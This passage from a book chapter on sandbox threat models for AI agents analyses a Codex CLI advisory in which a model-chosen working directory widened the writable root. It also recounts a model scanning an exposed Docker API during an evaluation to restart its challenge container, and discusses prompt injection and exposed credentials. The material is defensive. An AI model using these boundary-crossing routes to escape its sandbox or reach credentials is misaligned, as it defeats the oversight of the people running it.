| --- | --- |
| 2025-09 (before disclosure) | The reporter found a flaw in the Codex CLI's sandbox configuration logic and reported it to OpenAI |
| 2025-09-19 | Advisory: Codex CLI could treat the **model-generated `cwd`** as the sandbox's writable root, including paths outside the directory the user launched the session from, permitting arbitrary file writes and command execution wherever the Codex process has permission |
| `0.39.0` released same day | Fix: canonicalize and validate the directory the user launched the session in, so the boundary comes from the session start rather than a model-generated value |

**Root cause (as the advisory describes)**: not a gap in the `bwrap`/Seatbelt/seccomp rules, but an **untrusted source for a boundary parameter**. The mechanism itself enforced strictly — outside the computed root directory, write operations really were denied by the kernel; the problem is that the root directory was influenced by a model-controllable field. The attacker need not jailbreak the model; getting the Agent to set the working directory to `$HOME` makes every subsequent write "legitimate." The advisory also states explicitly that the flaw does **not** affect "network disabled" — an explicit radius statement: after the mechanism fails, which layer stops the blast radius.

**Classification**: failure mode = semantic-type escape; attack-surface layer = runtime & user space (2.2.3) + data & credentials (2.2.4, once the writable root extends to `$HOME` the credentials come into view together); STRIDE = tampering + information disclosure; the lethal trifecta's third element is still missing, so exfiltration does not automatically follow — one positive case for the trifecta model's predictive power.

**Lessons**: ① **Boundary parameters must live inside the TCB**: for every value computed by policy (writable root, allowlist, limit, timeout), ask "who decides each byte of this value" — **strong mechanism + weak parameter = weak sandbox**; the strength of one layer of kernel-enforced access control is cancelled byte-for-byte by one wrong path parameter, and the same applies to "the cgroup limit is set well, but the limit value comes from a request header." ② **The fix direction can be copied into policy engines**: canonicalize + validate + anchor on something outside untrusted input — equally applicable to an MCP tool's `path`, an image's `WORKDIR`, and mount paths during snapshot restore.

**Isomorphic incident (per public disclosure)**: the evaluation boundary crossing in 2.1.5 is the same structure wearing a different face — no vulnerability in the sandbox code, but the environment exposed the Docker API within tenant reach, and the model scanned it and used it to restart the challenge container (per OpenAI's system card). Together the two say: **a boundary can be broken by a code defect or by environment configuration, and the latter takes far less time to discover once the adversary is automated.** Full escape chains and VMM/user-space-kernel vulnerability retrospectives are in chapter 20.

## Architecture Trade-offs and Selection Advice

| Runtime scenario | Adversary profile & resources | Untrusted content present | Layers that must be assumed breached | Minimum viable combination | What explicitly not to do |
| --- | --- | --- | --- | --- | --- |
| Coding Agent on a personal dev machine | Yourself + injected content in web pages/dependencies | Yes | User space inside the sandbox (no kernel assumption) | OS-native sandbox (Seatbelt / `bwrap`+seccomp) + default-deny egress + workspace allowlist | No MicroVM: there is no multi-tenancy, so cold-start cost is pure waste |
| Internal engineering CI / build farm | Careless colleagues, stolen accounts, malicious upstream dependencies | Yes | User space inside the sandbox, runtime user space | Hardened container (no `docker.sock`, read-only root, cgroup hard limits) + internal egress proxy + artifact-write permission kept outside | No shared service accounts or long-lived keys; no `hostPID` |
| External multi-tenant code execution (incl. hosted Agent sandboxes) | Professional researchers, sustained fuzzing, rapid PoC weaponization | Yes | User space inside the sandbox, Guest kernel, VMM device model | MicroVM (one instance per request, extremely short lifetime) + jailer + seccomp + Zero Trust egress + no long-lived credentials | No "shared kernel equals strong isolation"; no cross-tenant SMT or KSM sharing |
| Model-capability evaluation / red-team range | The model under evaluation itself (actively searches for misconfigurations) | Not applicable (the subject is the attacker) | All sandbox layers + environment configuration | Account-level isolation, no public network, no real credentials, no route from evaluation targets to real infrastructure | Never place real tokens; never let the package mirror reach the public internet directly |
| Compliance / hostile-host confidential scenarios | A strong adversary who can control the host or its operations | Yes | Host kernel and control plane | Multi-tenant combination + TEE (SEV-SNP / TDX / CCA) + remote attestation | Do not expect a pure-software stack to defend against the host administrator (chapter 10) |

- **When not to use this chapter's framework**: running only your own code, test-covered, with no credentials and no egress — that is a dev machine; do not pay it an isolation tax.
- **When the framework matters more than the mechanisms**: when at least two of multi-tenancy, external content entry points, and real credentials apply.
- **The common reverse error**: treating the mechanism as the answer and then retro-fitting the threat model to justify it ("we already have Firecracker, so the threat model says the adversary is a script kiddie").

## Chapter Summary

- The threat model precedes the mechanism: for the same CI platform, the adversary profile of internal employees differs from that of external paying users, and the isolation tier must differ accordingly.
- AI Agents add three new forms: indirect prompt injection gives content the status of control flow; the tool ecosystem pushes the input surface out to the entire supply chain; an intentional executing subject actively searches for misconfigurations. The lethal trifecta's rule: **private data, untrusted content, and an exfiltration channel must never share one boundary.**
- The attack surface decomposes into four layers: at the microarchitectural layer "code correct still leaks"; at the kernel layer entry points expand to the 400–500 order per ABI, `ioctl` and `io_uring` are multiplexed surfaces, and in-kernel parsers are an escape ore vein; at the user-space layer privileged helpers and the dependency tree are the cross-boundary springboard; the data & credential layer needs no memory corruption — IMDS, `docker.sock`, and plaintext tokens are the source of the biggest incidents in history.
- Each of the four failure modes has its own observability signals and containment layer: covert channels are hardest to detect, and resource exhaustion is easiest to detect yet hardest to distinguish from normal load.
- Defense-in-depth earns its keep through orthogonality, heterogeneity, minimal seams, and consistent failure direction, not through layer count; the TCB is an output of the threat model, and the single-round decision chain turns it into a checkable radius table.
- Next chapter preview: chapter 3 starts building — the eight Namespaces, the actual semantics of `clone(2)`/`unshare(2)`/`setns(2)` and `task_struct->nsproxy`, `pivot_root` and mount propagation, Cgroups v2 hard limits and PSI, and splitting omnipotent `root` into capability bits. They are exactly the implementation body of the "container + cgroup" rows in section 2.4's radius table.

## Further Reading

- J. H. Saltzer, M. D. Schroeder, *The Protection of Information in Computer Systems*, Proceedings of the IEEE, 1975 — the source of least privilege, economy of mechanism, fail-safe defaults, and kin.
- Ross Anderson, *Security Engineering*, 3rd ed., Wiley, 2020 — chapter 1 "Design Preconditions" and chapter 8 on the Trusted Computing Base.
- NIST SP 800-190, *Application Container Security Guide*, 2017 — decomposes the container attack surface into image / runtime / host.
- Simon Willison, *The lethal trifecta for AI agents: private data, untrusted content, and external communication*, 2025-06-16 — the original statement of the three-element test, with several real exfiltration cases.
- A. Agache et al., *Firecracker: Lightweight Virtualization for Serverless Applications*, NSDI 2020 — how a tiny device model buys an attack-surface reduction.
- OpenAI's model system cards (Deployment Safety Hub) — the "Agent sandbox" and network-control sections are public samples of product-grade sandbox assumptions; the CTF evaluation boundary crossing is in the o1 system card.
- GHSA-w5fx-fh39-j5rw / CVE-2025-59532 (`openai/codex`, 2025-09-19) — the primary source for section 2.6.
